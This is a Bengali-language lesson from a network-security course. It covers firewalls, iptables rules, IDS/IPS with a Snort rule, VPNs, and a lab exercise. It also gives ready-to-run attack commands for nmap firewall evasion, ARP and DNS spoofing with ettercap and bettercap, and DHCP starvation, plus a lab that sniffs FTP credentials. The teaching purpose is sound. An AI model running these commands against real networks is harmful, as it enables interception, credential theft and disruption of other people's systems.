# ক্লাস ১২: নেটওয়ার্ক সিকিউরিটি ও ফায়ারওয়াল 🔥

## 📌 এই ক্লাসে যা শিখবেন

- ফায়ারওয়াল কী ও প্রকারভেদ
- IDS/IPS (Intrusion Detection/Prevention)
- VPN (Virtual Private Network)
- নেটওয়ার্ক আক্রমণ ও প্রতিরোধ
- Sniffing ও Man-in-the-Middle

---

## ১. ফায়ারওয়াল

### প্রকারভেদ

| ধরন             | কাজ                               | উদাহরণ                  |
| --------------- | --------------------------------- | ----------------------- |
| Packet Filter   | IP/Port ভিত্তিক ফিল্টার           | iptables, pf            |
| Stateful        | Connection state ট্র্যাক          | Linux nftables          |
| Application/WAF | Layer 7 ইন্সপেকশন                 | ModSecurity, Cloudflare |
| Next-Gen (NGFW) | DPI + IPS + Application awareness | Palo Alto, Fortinet     |

### iptables (Linux Firewall)

```bash
# চেইন দেখুন
sudo iptables -L -n -v

# সব ইনকামিং ব্লক
sudo iptables -P INPUT DROP

# SSH allow
sudo iptables -A INPUT -p tcp --dport 22 -j ACCEPT

# Specific IP block
sudo iptables -A INPUT -s 10.10.10.5 -j DROP

# Established connections allow
sudo iptables -A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT

# Rules সেভ
sudo iptables-save > /etc/iptables/rules.v4
```

### ফায়ারওয়াল বাইপাস (Pentester দৃষ্টিকোণ)

```bash
# Fragmentation
nmap -f target.com

# Decoys
nmap -D RND:10 target.com

# Source port change
nmap --source-port 53 target.com

# Alternative protocols
# HTTP over DNS (dnscat2)
# ICMP tunneling (ptunnel)
# SSH tunneling
ssh -D 9050 user@server  # SOCKS proxy
```

---

## ২. IDS/IPS

```
IDS (Intrusion Detection System):
├── Detection only — শুধু Alert দেয়
├── NIDS (Network-based) → Snort, Suricata
└── HIDS (Host-based) → OSSEC, Wazuh

IPS (Intrusion Prevention System):
├── Detection + Prevention — ব্লকও করে
└── ইনলাইনে বসে, রিয়েল-টাইমে আক্রমণ ব্লক

IDS/IPS Evasion:
├── Fragmentation — প্যাকেট ভেঙে পাঠানো
├── Encoding — Payload encode করা
├── Timing — ধীরে ধীরে স্ক্যান
├── Encryption — SSL/TLS ট্রাফিক
└── Polymorphic payloads — প্রতিবার ভিন্ন সিগনেচার
```

### Snort Rule উদাহরণ

```
alert tcp any any -> $HOME_NET 80 (msg:"SQL Injection Attempt";
content:"UNION SELECT"; nocase; sid:1000001; rev:1;)
```

---

## ৩. VPN (Virtual Private Network)

```
VPN প্রোটোকল:
├── OpenVPN → ওপেন সোর্স, সিকিউর
├── WireGuard → আধুনিক, দ্রুত, সরল
├── IPSec → এন্টারপ্রাইজ স্ট্যান্ডার্ড
├── PPTP → পুরনো, অসিকিউর ⚠️
└── L2TP/IPSec → মোটামুটি সিকিউর

পেনটেস্টিং এ VPN:
├── টার্গেট নেটওয়ার্কে VPN দিয়ে কানেক্ট
├── VPN credentials brute force
├── VPN misconfigurations খোঁজা
└── Split tunneling exploitation
```

---

## ৪. নেটওয়ার্ক আক্রমণ

### ARP Spoofing / MITM

```bash
# ARP Spoofing (arpspoof)
echo 1 > /proc/sys/net/ipv4/ip_forward
arpspoof -i eth0 -t 192.168.1.100 -r 192.168.1.1

# Ettercap (MITM)
ettercap -T -q -i eth0 -M arp:remote /192.168.1.100// /192.168.1.1//

# Bettercap (আধুনিক)
sudo bettercap -iface eth0
> net.probe on
> set arp.spoof.targets 192.168.1.100
> arp.spoof on
> net.sniff on
```

### DNS Spoofing

```bash
# Ettercap দিয়ে DNS spoof
# /etc/ettercap/etter.dns ফাইলে:
*.facebook.com A 192.168.1.50

ettercap -T -q -i eth0 -P dns_spoof -M arp:remote /target// /gateway//
```

### DHCP Starvation

```bash
# Yersinia
yersinia dhcp -attack 1  # DHCP Starvation
```

### DoS/DDoS আক্রমণ (⚠️ শুধু ল্যাবে!)

```
ধরন:
├── SYN Flood → Half-open TCP connections
├── UDP Flood → ব্যান্ডউইডথ ওভারলোড
├── HTTP Flood → ওয়েব সার্ভার ওভারলোড
├── Slowloris → ধীর HTTP connections
├── DNS Amplification → DNS সার্ভার ব্যবহার করে বড় আক্রমণ
└── Ping of Death → বড় ICMP প্যাকেট

DDoS Tools (শিক্ষামূলক):
├── hping3 → Packet crafting
├── LOIC → Open source DoS (ব্যবহার করবেন না!)
└── Slowloris → Slow HTTP Attack
```

---

## ৫. Wireshark দিয়ে ট্রাফিক অ্যানালাইসিস

```
গুরুত্বপূর্ণ ফিল্টার:
├── ip.addr == 192.168.1.100
├── tcp.port == 80
├── http.request.method == "POST"
├── dns
├── tcp.flags.syn == 1
├── ftp
├── contains "password"
└── tcp.stream eq 0 (Follow TCP Stream)
```

---

## ৬. ল্যাব অনুশীলন

### ল্যাব: ARP Spoofing ও Packet Capture

```bash
# Kali থেকে:
# Step 1: IP forwarding enable
echo 1 > /proc/sys/net/ipv4/ip_forward

# Step 2: ARP spoof শুরু
arpspoof -i eth1 -t 192.168.56.102 -r 192.168.56.1

# Step 3: Wireshark চালু করুন
# eth1 ইন্টারফেসে capture শুরু করুন
# Metasploitable থেকে FTP login করুন
# Wireshark এ credentials দেখুন!
```

---

## ✅ চেকলিস্ট

- [ ] ফায়ারওয়াল প্রকারভেদ ও iptables জানি
- [ ] IDS/IPS কী ও কিভাবে কাজ করে বুঝি
- [ ] VPN কনসেপ্ট জানি
- [ ] ARP Spoofing / MITM বুঝি ও ল্যাবে করেছি
- [ ] Wireshark ফিল্টার ব্যবহার করতে পারি

---

[⬅️ আগের ক্লাস](class-11.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ১৩ — ওয়্যারলেস সিকিউরিটি](class-13.md)
